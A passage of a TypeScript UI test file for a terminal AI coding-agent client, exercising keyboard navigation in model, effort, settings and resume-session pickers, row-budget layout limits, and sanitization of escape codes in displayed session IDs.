          onClose: vi.fn(),
        }),
      [],
      4,
      [],
    ],
    [
      "EffortPicker with a 4-row budget",
      () =>
        React.createElement(EffortPicker, {
          session: effortSession(),
          maxHeightRows: 4,
          onSelect: vi.fn(),
          onClose: vi.fn(),
        }),
      [],
      4,
      [],
    ],
  ] as const)("%s", async (_name, element, keys, maxRows, sees) => {
    const view = await mount(element());
    await view.run(...keys, { sees: [...sees] });
    expect(view.frame().split("\n").length).toBeLessThanOrEqual(maxRows);
  });

  it("applies the effort step to the model moved to in the same chunk", async () => {
    const onSelect = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session: modelSession({ modelId: "gemini-4-neon", thoughtLevel: "high" }),
          hasHistory: false,
          onSelect,
          onClose: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B\u001b[C\r");
    });
    expect(onSelect).toHaveBeenCalledExactlyOnceWith("claude-opus-5-5", "high");
  });

  it.each([
    ["\u001b[B\u001b[C\r", { builderModelId: "gemini-4-neon", builderEffort: "medium" }],
    ["\t\u001b[C\r", { plannerModelId: "gemini-4-neon", plannerEffort: "xhigh" }],
  ])("CustomOrchestratorView applies what %j reached in one chunk", async (keys, expected) => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
      ],
      modelThoughtLevels: {
        "gemini-4-neon": ["low", "medium", "high"],
        "gemini-4-hydrogen": ["low", "medium", "high", "xhigh"],
      },
    });
    const onApply = vi.fn();
    let inst!: ReturnType<typeof render>;
    await act(async () => {
      inst = render(
        React.createElement(CustomOrchestratorView, {
          session,
          models: session.availableModels,
          orchestratorConfig: {
            ...DEFAULT_ORCHESTRATOR_CONFIG,
            planner: { model: "gemini-4-neon", effort: "high" },
            builder: { model: "gemini-4-hydrogen", effort: "medium" },
          },
          onApply,
          onBack: vi.fn(),
        }),
      );
    });
    await act(async () => {
      inst.stdin.write(keys);
    });
    expect(onApply).toHaveBeenCalledTimes(1);
    expect(onApply.mock.calls[0]![0]).toMatchObject(expected);
    await act(async () => {
      inst.unmount();
    });
  });
});

describe("EffortPicker", () => {
  const orchestrator = { modelId: "gemini-pro-orchestrator-neon", thoughtLevel: "", availableThoughtLevels: [] };

  it.each([
    ["Enter applies for this session", {}, [RIGHT, ENTER], [["high", { saveAsDefault: false }]], 0],
    ["← then Enter", {}, [LEFT, ENTER], [["low", { saveAsDefault: false }]], 0],
    ["s saves as default", {}, [RIGHT, "s"], [["high", { saveAsDefault: true }]], 0],
    ["S saves as default", {}, [RIGHT, "S"], [["high", { saveAsDefault: true }]], 0],
    ["Esc closes", {}, [ESC], [], 1],
    [
      "fixed effort: keys are ignored, Enter closes",
      orchestrator,
      [{ sees: [/can't be changed for Orchestrator \(Neon\)/] }, RIGHT, "s", ENTER],
      [],
      1,
    ],
    ["fixed effort: Esc closes", orchestrator, [ESC], [], 1],
  ] as const)("%s", async (_name, overrides, steps, selects, closes) => {
    const onSelect = vi.fn();
    const onClose = vi.fn();
    const view = await mount(
      React.createElement(EffortPicker, {
        session: effortSession({ thoughtLevel: "medium", ...overrides } as Partial<SessionState>),
        onSelect,
        onClose,
      }),
    );
    await view.run(...(steps as readonly Step[]));
    expect(onSelect.mock.calls).toEqual(selects);
    expect(onClose).toHaveBeenCalledTimes(closes);
  });

  function turns(effort: string, count: number, totalTokens: number): TurnStatRecord[] {
    return Array.from({ length: count }, (_, i) => ({
      ts: 1000 + i,
      sessionId: sid("s-1"),
      modelId: "gemini-4-neon",
      effort,
      inputTokens: totalTokens * 0.4,
      outputTokens: totalTokens * 0.4,
      cachedReadTokens: 0,
      cachedWriteTokens: 0,
      thoughtTokens: totalTokens * 0.2,
      totalTokens,
    }));
  }

  it.each([
    ["5 turns on high and medium", 5, 5, [], true],
    ["on the default level itself", 5, 5, [LEFT], false],
    ["xhigh has only 3 turns", 5, 5, [RIGHT], false],
    ["medium has only 4 turns", 4, 5, [], false],
  ] as const)("effort multiplier: %s -> shown %s", async (_name, mediumTurns, highTurns, keys, shown) => {
    const view = await mount(
      React.createElement(EffortPicker, {
        session: effortSession({ modelId: "gemini-4-neon", thoughtLevel: "high" }),
        statsTurns: [
          ...turns("medium", mediumTurns, 500),
          ...turns("high", highTurns, 1000),
          ...turns("xhigh", 3, 1500),
        ],
        onSelect: vi.fn(),
        onClose: vi.fn(),
      }),
    );
    await view.run(...keys);
    if (shown) expect(view.frame()).toContain(`≈2× vs medium · your last ${highTurns} turns`);
    else expect(view.frame()).not.toContain("vs medium");
  });

  it.each([
    ["CJK", ["低速", "最高"], 4],
    ["emoji", ["🐢a", "🔥b"], 3],
    ["combining marks", ["a\u0301b", "e\u0301c"], 2],
  ] as const)(
    "buildEffortSliderLayout uses cellWidth and cell-aware truncation for %s at exact-fit and one-cell-short widths",
    (_kind, labels, selectedCells) => {
      const wide = buildEffortSliderLayout(labels, 1, 80);
      expect(wide.mode).toBe("track");
      if (wide.mode !== "track") throw new Error("expected track");
      const labelRow = wide.labelCells.map((c) => c.text).join("");
      const exactTrackWidth = Math.max(cellWidth(wide.trackSegments.map((s) => s.text).join("")), cellWidth(labelRow));
      expect(buildEffortSliderLayout(labels, 1, exactTrackWidth).mode).toBe("track");
      const shortTrack = buildEffortSliderLayout(labels, 1, exactTrackWidth - 1);
      expect(shortTrack.mode).toBe("compact");

      const minTrackCells = 3; // "●─◉" (2 levels, connector=1, no arrows)
      const exactCompactWidth = minTrackCells + 1 + selectedCells;
      const exactCompact = buildEffortSliderLayout(labels, 1, exactCompactWidth, true);
      expect(exactCompact.mode).toBe("compact");
      if (exactCompact.mode !== "compact") throw new Error("expected compact");
      expect(exactCompact.selectedLabel).toBe(labels[1]);
      expect(
        exactCompact.trackSegments.reduce((sum, seg) => sum + cellWidth(seg.text), 0) +
          1 +
          cellWidth(exactCompact.selectedLabel),
      ).toBeLessThanOrEqual(exactCompactWidth);

      const oneShortCompact = buildEffortSliderLayout(labels, 1, exactCompactWidth - 1, true);
      expect(oneShortCompact.mode).toBe("compact");
      if (oneShortCompact.mode !== "compact") throw new Error("expected compact");
      expect(oneShortCompact.selectedLabel).not.toBe(labels[1]);
      expect(
        oneShortCompact.trackSegments.reduce((sum, seg) => sum + cellWidth(seg.text), 0) +
          (oneShortCompact.selectedLabel ? 1 + cellWidth(oneShortCompact.selectedLabel) : 0),
      ).toBeLessThanOrEqual(exactCompactWidth - 1);
    },
  );
});

describe("ConfigPicker", () => {
  it.each([
    ["cyan", "teal", [DOWN, DOWN, ENTER], "indigo"],
    ["green", "mint", [ENTER], "mint"],
    ["yellow", "amber", [ENTER], "amber"],
    ["magenta", "lavender", [ENTER], "lavender"],
    ["blue", "sky", [ENTER], "sky"],
    ["red", "coral", [ENTER], "coral"],
    ["white", "sand", [ENTER], "sand"],
  ] as const)("color: current %s is shown as %s, keys select %s", async (alias, canonical, keys, selected) => {
    const onSelectColor = vi.fn();
    const onSelectConfig = vi.fn();
    const view = await mount(
      React.createElement(ConfigPicker, {
        kind: "color",
        session: pickerSession(),
        currentColor: alias,
        onSelectConfig,
        onSelectColor,
        onClose: vi.fn(),
      }),
    );
    expect(view.frame()).toContain("Select session color");
    const currentLine =
      view
        .frame()
        .split("\n")
        .find((line) => line.includes("(current)")) ?? "";
    expect(currentLine).toContain(canonical);
    await view.run(...keys);
    expect(onSelectColor).toHaveBeenCalledWith(selected);
    expect(onSelectConfig).not.toHaveBeenCalled();
  });
});

describe("<SettingsModal />", () => {
  const baseConfig: LocalConfig = {
    fileIcons: "unicode",
    chatDetail: "detailed",
    defaultMode: "auto",
    quotaEnabled: true,
    stickyHeader: true,
    headerSize: "full",
    chrome: "standard",
    theme: "auto",
    colorblind: false,
    showHints: true,
    sharedCheckoutWarning: true,
    fileCheckpoints: false,
  };

  it("navigates tabs with ←/→, loads stats lazily, shows 'no session' rows, and Esc unwinds search and editing before closing", async () => {
    const turns = makeStatsTurns();
    const getTurns = vi.fn(() => turns);
    const statsStore: LocalStatsStore = { getTurns, recordTurn: vi.fn(), subscribe: vi.fn(() => () => {}) };
    const props = makeProps({ initialTab: "status", statsTurns: undefined, statsStore });
    const view = await mount(React.createElement(SettingsModal, props));
    await view.run(
      { sees: ["Status", "Config", "Usage", "Stats", "sess-1234"] },
      RIGHT,
      { sees: ["Quota polling"] },
      RIGHT,
      { sees: ["Gemini Models"] },
    );
    expect(getTurns).not.toHaveBeenCalled();
    await view.run(
      RIGHT,
      { sees: ["Favorite"] },
      LEFT,
      { sees: ["Gemini Models"] },
      LEFT,
      { sees: ["Quota polling"] },
      LEFT,
      { sees: ["sess-1234"] },
    );
    expect(getTurns).toHaveBeenCalled();
    await view.run(ESC);
    expect(props.onClose).toHaveBeenCalledTimes(1);
    await view.unmount();

    const noSession = await mount(
      React.createElement(
        SettingsModal,
        makeProps({ initialTab: "status", session: null, accountTier: { id: "pro", name: "Google AI Pro" } }),
      ),
    );
    await noSession.run(
      { sees: ["v0.1.0", "1.5.25", "Google AI Pro", "/workspace/supergravity", "no session"] },
      RIGHT,
      { sees: ["Quota"] },
      RIGHT,
      { sees: ["Session tokens"] },
      RIGHT,
      { sees: ["All time"] },
    );
    await noSession.unmount();

    const onClose = vi.fn();
    const esc = await mount(React.createElement(SettingsModal, makeProps({ initialTab: "config", onClose })), [
      onClose,
    ]);
    await esc.run("/", KITTY_ESC, { quiet: true }, "/", KITTY_ESC + KITTY_ESC);
    expect(onClose).toHaveBeenCalledTimes(1);
    onClose.mockClear();
    await esc.run("quota", { sees: ["quota"] }, KITTY_ESC + KITTY_ESC);
    expect(onClose).toHaveBeenCalledTimes(1);
    await esc.unmount();

    const onCloseEditing = vi.fn();
    const editing = await mount(
      React.createElement(SettingsModal, makeProps({ initialTab: "config", onClose: onCloseEditing })),
    );
    await editing.run(
      ...Array<string>(9).fill(DOWN),
      ENTER,
      { sees: ["Applies on next launch"] },
      KITTY_ESC + KITTY_ESC,
    );
    expect(onCloseEditing).toHaveBeenCalledTimes(1);
    onCloseEditing.mockClear();
    await editing.run(
      "compact",
      DOWN,
      DOWN,
      ENTER,
      { sees: ["Applies on next launch"] },
      KITTY_ESC + KITTY_ESC + KITTY_ESC,
    );
    expect(onCloseEditing).toHaveBeenCalledTimes(1);
  });

  it("under NO_COLOR (color mode none) the context panel emits no color SGR at all", async () => {
    const prevLevel = chalk.level;
    chalk.level = 3;
    const renderPanel = async (colorMode: ColorMode) => {
      const stdout = Object.assign(new PassThrough(), { isTTY: true, columns: 80, rows: 24 });
      const stdin = Object.assign(new PassThrough(), {
        isTTY: true,
        setRawMode: () => stdin,
        ref: () => stdin,
        unref: () => stdin,
      });
      let raw = "";
      stdout.on("data", (chunk: Buffer) => {
        raw += chunk.toString();
      });
      let instance!: ReturnType<typeof inkRender>;
      await act(async () => {
        instance = inkRender(
          <ThemeProvider modelId="gemini-2.5-pro" colorMode={colorMode}>
            <ContextPanel
              session={settingsSession({ contextUsage: { used: 384_000, size: 400_000 } })}
              launchAutoCompact={null}
              columns={80}
              onClose={vi.fn()}
            />
          </ThemeProvider>,
          {
            stdout: stdout as unknown as NodeJS.WriteStream,
            stdin: stdin as unknown as NodeJS.ReadStream,
            debug: true,
            exitOnCtrlC: false,
            patchConsole: false,
          },
        );
      });
      await vi.waitFor(() => expect(stripVTControlCharacters(raw)).toContain("96%"));
      await act(async () => {
        instance.unmount();
      });
      return raw;
    };
    const COLOR_SGR = /\u001b\[(?:[0-9]+;)*(?:3[0-9]|4[0-9]|9[0-7]|10[0-7])(?:;[0-9]+)*m/;
    try {
      expect(await renderPanel("truecolor")).toMatch(COLOR_SGR);
      expect(await renderPanel("none")).not.toMatch(COLOR_SGR);
    } finally {
      chalk.level = prevLevel;
    }
  });

  it.each<[string, Partial<LocalConfig>, Step[], object[], number?]>([
    [
      "Default model cycles from the session catalog; the mode row shows its description",
      { defaultMode: "accept-edits" },
      [{ sees: ["Default model", "agy default", "Auto-accept file edits"] }, ENTER],
      [{ defaultModel: "gemini-2.5-pro" }],
    ],
    ["Default mode cycles", { defaultMode: "accept-edits" }, [DOWN, ENTER], [{ defaultMode: "default" }]],
    ["Quota polling toggles", {}, [DOWN, DOWN, ENTER], [{ quotaEnabled: false }]],
    [
      "Quota polling back on",
      { quotaEnabled: false },
      ["quota polling", { sees: [/Quota polling.*off/] }, ENTER],
      [{ quotaEnabled: true }],
    ],
    ["Default effort cycles", { defaultEffort: "low" }, ["default effort", ENTER], [{ defaultEffort: "medium" }]],
    [
      "Session header toggles with Space",
      {},
      [{ sees: ["pinned"] }, DOWN, DOWN, DOWN, DOWN, " "],
      [{ stickyHeader: false }],
    ],
    [
      "Session header back to pinned",
      { stickyHeader: false },
      [{ sees: ["scroll with chat"] }, DOWN, DOWN, DOWN, DOWN, " "],
      [{ stickyHeader: true }],
    ],
    ["Header size full -> small", {}, [{ sees: ["Header size"] }, "header size", ENTER], [{ headerSize: "small" }]],
    [
      "Header size small -> full",
      { headerSize: "small" },
      [{ sees: ["small"] }, "header size", ENTER],
      [{ headerSize: "full" }],
    ],
    ["Chrome standard -> compact", {}, [{ sees: ["Chrome"] }, "chrome", ENTER], [{ chrome: "compact" }]],
    [
      "Chrome compact -> standard",
      { chrome: "compact" },
      [{ sees: ["compact"] }, "chrome", ENTER],
      [{ chrome: "standard" }],
    ],
    ["Theme auto -> dark", {}, [{ sees: ["Theme"] }, "theme", ENTER], [{ theme: "dark" }]],
    ["Theme dark -> light", { theme: "dark" }, ["theme", ENTER], [{ theme: "light" }]],
    ["Theme light -> auto", { theme: "light" }, ["theme", ENTER], [{ theme: "auto" }]],
    ["Show hints toggle", {}, ["show hints", ENTER], [{ showHints: false }]],
    ["Shared checkout warning toggle", {}, ["shared checkout", ENTER], [{ sharedCheckoutWarning: false }]],
    ["Colorblind palette toggle", {}, ["colorblind", ENTER], [{ colorblind: true }]],
    ["File icons cycle", {}, ["file icons", ENTER], [{ fileIcons: "nerd" }]],
    ["Chat view cycles", {}, ["chat view", ENTER], [{ chatDetail: "balanced" }]],
    ["Notifications toggle", {}, ["notifications", ENTER], [{ notifications: false }]],
    [
      "Orchestrator toggles; xhigh builder effort warns",
      { orchestrator: orchestratorConfig({ builder: { effort: "xhigh" } }) },
      [
        {
          sees: ["Orchestrator", "Max parallel builders", "Builder effort", "tier-spread savings", "Planner keepalive"],
        },
        "orchestrator",
        ENTER,
      ],
      [{ orchestrator: { enabled: true } }],
    ],
    [
      "Max parallel builders steps up",
      { orchestrator: orchestratorConfig() },
      ["max parallel", ENTER],
      [{ orchestrator: { maxParallel: 4 } }],
    ],
    [
      "Builder effort cycles",
      { orchestrator: orchestratorConfig({ builder: { effort: "xhigh" } }) },
      ["builder effort", ENTER],
      [{ orchestrator: { builder: { effort: "max" } } }],
    ],
    [
      "Planner keepalive toggles",
      { orchestrator: orchestratorConfig() },
      ["keepalive", ENTER],
      [{ orchestrator: { plannerCacheKeepalive: { enabled: true, onlyWhileBuildersActive: true } } }],
    ],
    [
      "search narrows the list; Esc clears it before closing",
      { autoCompactOverride: "600K" },
      [
        { sees: ["Quota polling", "Default effort", "Session header", "Auto-compact threshold"] },
        "header",
        { sees: ["Session header"], lacks: ["Quota polling", "Default effort", "Auto-compact threshold"] },
        ESC,
        { sees: ["Quota polling", "Session header"], quiet: true },
        "/compact",
        { sees: ["Auto-compact threshold"], lacks: ["Quota polling"] },
        ESC,
        { quiet: true },
        ESC,
      ],
      [],
      1,
    ],
    [
      "auto-compact rejects 'off'",
      {},
      ["threshold", ENTER, { sees: ["Applies on next launch"] }, "off", ENTER, { sees: [/invalid/i] }],
      [],
    ],
    ["auto-compact rejects '150%'", {}, ["threshold", ENTER, "150%", ENTER, { sees: [/invalid/i] }], []],
    [
      "auto-compact accepts '600K' after Backspace edits",
      {},
      ["threshold", ENTER, "off", ENTER, "\x7f\x7f\x7f", "600K", ENTER],
      [{ autoCompactOverride: "600K" }],
    ],
    ["auto-compact: empty clears", {}, ["threshold", ENTER, ENTER], [{ autoCompactOverride: undefined }]],
    [
      "auto-compact: 'default' clears",
      { autoCompactOverride: "600K" },
      ["threshold", ENTER, "\x7f\x7f\x7f\x7f", "default", ENTER],
      [{ autoCompactOverride: undefined }],
    ],
    [
      "auto-compact: ←/→ don't switch tabs while editing; Esc leaves the editor, not the modal",
      {},
      [
        "threshold",
        ENTER,
        "500K",
        RIGHT,
        { sees: ["Auto-compact threshold:"] },
        ESC,
        { sees: ["Auto-compact threshold"] },
      ],
      [],
    ],
  ])("%s", async (_name, config, steps, patches, closes) => {
    const onUpdateConfig = vi.fn();
    const onClose = vi.fn();
    const props = makeProps({
      initialTab: "config",
      localConfig: { ...baseConfig, ...config },
      session: settingsSession({
        availableModes: [
          { id: "default", name: "Default" },
          { id: "accept-edits", name: "Accept Edits", description: "Auto-accept file edits" },
        ],
      }),
      onUpdateConfig,
      onClose,
    });
    const view = await mount(React.createElement(SettingsModal, props), [onClose]);
    await view.run(...steps);
    expect(onUpdateConfig.mock.calls.map(([patch]) => patch)).toEqual(patches);
    expect(onClose).toHaveBeenCalledTimes(closes ?? 0);
  });

  it("drops whole auto-compact hints as the edited value takes up more cells", async () => {
    const tty = await renderTty(<SettingsModal {...makeProps({ initialTab: "config", columns: undefined })} />, {
      columns: 56,
    });
    const type = async (input: string) => {
      await act(async () => {
        tty.stdin.write(input);
      });
    };
    try {
      await type("threshold");
      await type(ENTER);
      const empty = await waitForFrame(tty.getLastFrame, (frame) => frame.includes("Enter save"));
      expect(empty).toMatch(/Enter save · Esc cancel\)/);
      await type("600K");
      const short = await waitForFrame(tty.getLastFrame, (frame) => frame.includes("600K"));
      expect(short).toMatch(/600K +\(Enter save\)/);
      await type("界界界界界界");
      const long = await waitForFrame(tty.getLastFrame, (frame) => frame.includes("界"));
      expect(long).toMatch(/600K界{6} +│/);
      await type(ENTER);
      await waitForFrame(tty.getLastFrame, (frame) => /invalid/i.test(frame));
    } finally {
      await tty.unmount();
    }
  });

  it("notes that a changed auto-compact threshold applies on next launch until the launch value matches", async () => {
    const props = makeProps({ initialTab: "config", localConfig: { ...baseConfig, autoCompactOverride: "600K" } });
    const view = await mount(React.createElement(SettingsModal, props));
    await view.run({ sees: ["Applies on next launch"] });
    await view.rerender(
      React.createElement(SettingsModal, { ...props, launchAutoCompact: parseAutoCompactOverride("600K") }),
    );
    await view.run({ lacks: ["Applies on next launch"] });
  });

  it("Usage tab shows quota buckets, session tokens and auto-compact %, refreshes on r, and has compact forms", async () => {
    const usage = {
      initialTab: "usage" as const,
      localConfig: { ...baseConfig, autoCompactOverride: "600K" },
      launchAutoCompact: parseAutoCompactOverride("600K"),
    };
    const props = makeProps(usage);
    const view = await mount(React.createElement(SettingsModal, props));
    await view.run(
      {
        sees: [
          "Gemini Models",
          /█+░+\s+12% used/,
          /█+░+\s+35% used · not started/,
          "4% used",
          "Claude and GPT models",
          "2.5k in",
          "500 out",
          "50% of auto-compact (600K)",
        ],
      },
      "r",
    );
    expect(props.onRefreshQuota).toHaveBeenCalledTimes(1);
    await view.unmount();

    const narrow = await renderTty(<SettingsModal {...makeProps({ ...usage, maxHeightRows: 5, columns: 54 })} />, {
      columns: 54,
      rows: 10,
    });
    const line = await waitForFrame(narrow.getLastFrame, (f) => f.includes("12%"));
    for (const pct of ["4%", "35%", "8%"]) expect(line).toContain(pct);
    await narrow.unmount();

    for (const [maxHeightRows, summary] of [
      [8, "5h: 12% used"],
      [5, /5h 12%.*Weekly 4%.*5h 35%.*Weekly 8%/],
    ] as const) {
      const compact = await mount(React.createElement(SettingsModal, makeProps({ ...usage, maxHeightRows })));
      await compact.run({ sees: [summary], lacks: [/[○◔◑◕●]/] });
      await compact.unmount();
    }
  });

  it("Stats tab: heatmap, models, totals, streak and breakdown; t cycles All time / 7d / 30d", async () => {
    vi.useFakeTimers({ toFake: ["Date"] });
    vi.setSystemTime(new Date(2026, 2, 10, 12));
    const view = await mount(React.createElement(SettingsModal, makeProps({ initialTab: "stats" })));
    await view.run(
      {
        sees: [
          "All time",
          /[·░▒▓█]/,
          "gemini-2.5-pro",
          "claude-opus-5-5",
          "12k",
          "Sessions: 3",
          "Active days: 4",
          "3d",
          "8.2k in",
          "2.7k out",
          "3.5k cached",
          "1.1k thought",
          /\/day|\/d/,
        ],
      },
      "t",
      { sees: ["7d", "6.5k"], lacks: ["claude-opus-5-5"] },
      "t",
      { sees: ["30d", "claude-opus-5-5"] },
      "t",
      { sees: ["All time"] },
    );
  });

  it.each(["status", "config", "usage", "stats"] as SettingsTab[])(
    "%s tab fits tight maxHeightRows (16, 10, 6, 4, 2, 1)",
    async (tab) => {
      for (const budget of [16, 10, 6, 4, 2, 1]) {
        const view = await mount(
          React.createElement(SettingsModal, makeProps({ initialTab: tab, maxHeightRows: budget, columns: 80 })),
        );
        expect(view.frame().split("\n").length).toBeLessThanOrEqual(budget);
        await view.unmount();
      }
    },
  );

  it("ConfigTabView keeps hook order across contentBudget <= 0 and > 0 transitions", async () => {
    const props = makeProps({ initialTab: "config" });
    const rows = buildConfigRows(props.localConfig, props.launchAutoCompact, {
      models: props.session!.availableModels,
      modes: props.session!.availableModes,
    });
    const element = (contentBudget: number) =>
      React.createElement(ConfigTabView, {
        innerColumns: 76,
        rows,
        selectedIndex: 0,
        windowStart: 0,
        searchQuery: "",
        searchFocused: false,
        editingAutoCompact: false,
        editBuffer: "",
        editError: null,
        contentBudget,
        listLayout: resolveConfigListLayout({
          rowCount: rows.length,
          editingAutoCompact: false,
          editError: null,
          searchQueryLength: 0,
          searchFocused: false,
          contentBudget,
        }),
      });
    const consoleError = vi.spyOn(console, "error").mockImplementation(() => {});
    try {
      const view = await mount(element(0));
      expect(view.frame().trim()).toBe("");
      await view.rerender(element(6));
      expect(view.frame()).toContain("Default model:");
      await view.rerender(element(0));
      expect(view.frame().trim()).toBe("");
      await view.unmount();
      expect(consoleError).not.toHaveBeenCalled();
    } finally {
      consoleError.mockRestore();
    }
  });
});

function orchestratorConfig(
  over: Partial<NonNullable<LocalConfig["orchestrator"]>> = {},
): NonNullable<LocalConfig["orchestrator"]> {
  return {
    enabled: false,
    planner: {},
    builder: {},
    maxParallel: 3,
    maxConsecutiveBuilderFailures: 2,
    builderIdleTtlSeconds: 300,
    maxBuilderTurnsBeforeRecycle: 12,
    plannerCacheKeepalive: {
      enabled: false,
      onlyWhileBuildersActive: true,
      intervalSeconds: 240,
      maxPings: 2,
      minContextTokens: 20_000,
    },
    ...over,
  } as NonNullable<LocalConfig["orchestrator"]>;
}

describe("<ResumePicker />", () => {
  const pastSessions = [
    { sessionId: sid("s-planner"), cwd: absPath("/w/app"), title: "Planner session" },
    { sessionId: sid("s-builder"), cwd: absPath("/w/app"), title: "Ephemeral builder" },
    { sessionId: sid("s-normal"), cwd: absPath("/w/app"), title: "Normal session" },
  ];

  it("filters by local title, cwd and ID and rejects pasted or modified actions", async () => {
    const onOrganize = vi.fn(),
      onResume = vi.fn();
    const tty = await renderTty(
      <ResumePicker
        listState={{ kind: "populated", sessions: pastSessions }}
        localMeta={{ "s-normal": { title: "Paper" } }}
        onOrganize={onOrganize}
        onResume={onResume}
        onClose={vi.fn()}
      />,
      { columns: 90, rows: 18 },
    );
    try {
      await waitForFrame(tty.getLastFrame, (f) => f.includes("Paper"));
      for (const key of ["\x1b[112;3:2u", "\x1b[97;3:3u", "\x1b[112;7u", "\x1b[97;4u", "\x1b[13;1:2u", "\x1b[13;1:3u"])
        tty.stdin.write(key);
      tty.stdin.write("pa");
      await waitForFrame(tty.getLastFrame, (f) => f.includes("filter: pa") && f.includes("Paper"));
      for (const term of ["s-builder", "/w/app"]) {
        await pressEsc(tty.stdin);
        tty.stdin.write("\x1b[200~" + term + "\x1b[201~");
        await waitForFrame(tty.getLastFrame, (f) => f.includes("filter: " + term) && f.includes("Ephemeral builder"));
      }
      expect(onOrganize).not.toHaveBeenCalled();
      expect(onResume).not.toHaveBeenCalled();
    } finally {
      await tty.unmount();
    }
  });
  it("gives the shortcut row back to past sessions and keeps the external turns note", async () => {
    const tty = await renderTty(
      <HintPreference value={false}>
        <ResumePicker listState={{ kind: "populated", sessions: pastSessions }} onResume={vi.fn()} onClose={vi.fn()} />
      </HintPreference>,
      { columns: 100, rows: 10 },
    );
    try {
      const frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Planner session"));
      expect(frame).toContain("Normal session");
      expect(frame).toContain("Ephemeral builder");
      expect(frame).not.toContain("navigate");
      expect(frame).toContain("separate agy window");
    } finally {
      await tty.unmount();
    }
  });

  it("allows retrying again when the same error object is reused after a loading transition", async () => {
    const onRetry = vi.fn();
    const sharedError = { kind: "error" as const, message: "session/list failed" };
    let inst!: ReturnType<typeof render>;
    await act(async () => {
      inst = render(<ResumePicker listState={sharedError} onResume={vi.fn()} onRetry={onRetry} onClose={vi.fn()} />);
    });
    try {
      await act(async () => {
        inst.stdin.write("\r");
        inst.stdin.write("\r");
      });
      expect(onRetry).toHaveBeenCalledTimes(1);

      await act(async () => {
        inst.rerender(
          <ResumePicker listState={{ kind: "loading" }} onResume={vi.fn()} onRetry={onRetry} onClose={vi.fn()} />,
        );
      });
      await act(async () => {
        inst.rerender(<ResumePicker listState={sharedError} onResume={vi.fn()} onRetry={onRetry} onClose={vi.fn()} />);
      });
      await act(async () => {
        inst.stdin.write("\r");
      });
      expect(onRetry).toHaveBeenCalledTimes(2);
    } finally {
      await act(async () => {
        inst.unmount();
      });
    }
  });

  it.each([
    [undefined, ["Planner session", "Normal session"], ["Ephemeral builder"]],
    ["  NORMAL ", ["Normal session"], ["Planner session", "Ephemeral builder"]],
    ["builder", [], ["Planner session", "Normal session", "Ephemeral builder"]],
  ])("filter %j", async (filter, shown, hidden) => {
    const view = await mount(
      React.createElement(ResumePicker, {
        listState: { kind: "populated", sessions: pastSessions },
        localMeta: {
          "s-planner": { role: "planner" },
          "s-builder": { role: "builder", parentSessionId: sid("s-planner") },
        },
        rows: 20,
        columns: 80,
        filter,
        onResume: vi.fn(),
        onClose: vi.fn(),
      }),
    );
    await view.run({ sees: shown, lacks: hidden });
  });

  it("orders newest valid updatedAt first, unknown/invalid dates last with stable ID ties, and formats relative time", async () => {
    vi.useFakeTimers();
    try {
      vi.setSystemTime(new Date("2026-12-14T12:00:00.000Z"));
      const view = await mount(
        React.createElement(ResumePicker, {
          listState: {
            kind: "populated",
            sessions: [
              { sessionId: sid("id-invalid-b"), cwd: absPath("/w/app"), title: "Invalid B", updatedAt: "not-a-date" },
              {
                sessionId: sid("id-tie-b"),
                cwd: absPath("/w/app"),
                title: "Tie B",
                updatedAt: "2026-12-14T10:00:00.000Z",
              },
              { sessionId: sid("id-missing-a"), cwd: absPath("/w/app"), title: "Missing A" },
              {
                sessionId: sid("id-newest"),
                cwd: absPath("/w/app"),
                title: "Newest",
                updatedAt: "2026-12-14T11:55:00.000Z",
              },
              {
                sessionId: sid("id-tie-a"),
                cwd: absPath("/w/app"),
                title: "Tie A",
                updatedAt: "2026-12-14T10:00:00.000Z",
              },
              {
                sessionId: sid("id-oldest"),
                cwd: absPath("/w/app"),
                title: "Oldest",
                updatedAt: "2026-12-12T12:00:00.000Z",
              },
            ],
          },
          rows: 20,
          columns: 90,
          onResume: vi.fn(),
          onClose: vi.fn(),
        }),
      );
      const frame = view.frame();
      const order = ["Newest", "Tie A", "Tie B", "Oldest", "Invalid B", "Missing A"].map((label) =>
        frame.indexOf(label),
      );
      expect(order.every((idx) => idx >= 0)).toBe(true);
      expect(order).toEqual([...order].sort((a, b) => a - b));
      expect(frame).toContain("5m ago");
      expect(frame).toContain("2h ago");
      expect(frame).toContain("2d ago");
      expect(frame).not.toContain("NaN");
    } finally {
      vi.useRealTimers();
    }
  });

  it("widens colliding ID prefixes, sanitizes display without mutating raw IDs, and resumes the intended filtered match", async () => {
    vi.useFakeTimers();
    try {
      vi.setSystemTime(new Date("2026-12-14T12:00:00.000Z"));
      const onResume = vi.fn();
      const rawIdSecond = sid("session-2026-12-14-\u001b[31mb🐞-9999");
      const rawIdFirst = sid("session-2026-12-14-alpha-1111");
      const view = await mount(
        React.createElement(ResumePicker, {
          listState: {
            kind: "populated",
            sessions: [
              {
                sessionId: rawIdSecond,
                cwd: absPath("/w/app"),
                title: "Original second",
                updatedAt: "2026-12-14T11:00:00.000Z",
              },
              {
                sessionId: rawIdFirst,
                cwd: absPath("/w/app"),
                title: "Original first",
                updatedAt: "2026-12-14T11:30:00.000Z",
              },
              {
                sessionId: sid("session-2026-12-14-b🐝-other"),
                cwd: absPath("/w/app"),
                title: "Unrelated task",
                updatedAt: "2026-12-14T11:50:00.000Z",
              },
            ],
          },
          localMeta: {
            [rawIdFirst]: { title: "Deploy checklist" },
            [rawIdSecond]: { title: "Deploy checklist" },
          },
          filter: "deploy",
          rows: 20,
          columns: 90,
          onResume,
          onClose: vi.fn(),
        }),
      );
      const frame = view.frame();
      expect(frame).toContain("Deploy checklist");
      expect(frame).not.toContain("Unrelated task");
      expect(frame).not.toContain("\u001b[31m");
      expect(frame).toContain("session-2026-12-14-a");
      expect(frame).toContain("session-2026-12-14-b🐞");

      await view.run("\u001b[B", "\r");
      expect(onResume).toHaveBeenCalledTimes(1);
      expect(onResume).toHaveBeenCalledWith(rawIdSecond, "/w/app");
    } finally {
      vi.useRealTimers();
    }
  });

  it("keeps colliding IDs distinguishable and within bounds on narrow widths", async () => {
    vi.useFakeTimers();
    try {
      vi.setSystemTime(new Date("2026-12-14T12:00:00.000Z"));
      const view = await mount(
        React.createElement(ResumePicker, {
          listState: {
            kind: "populated",
            sessions: [
              {
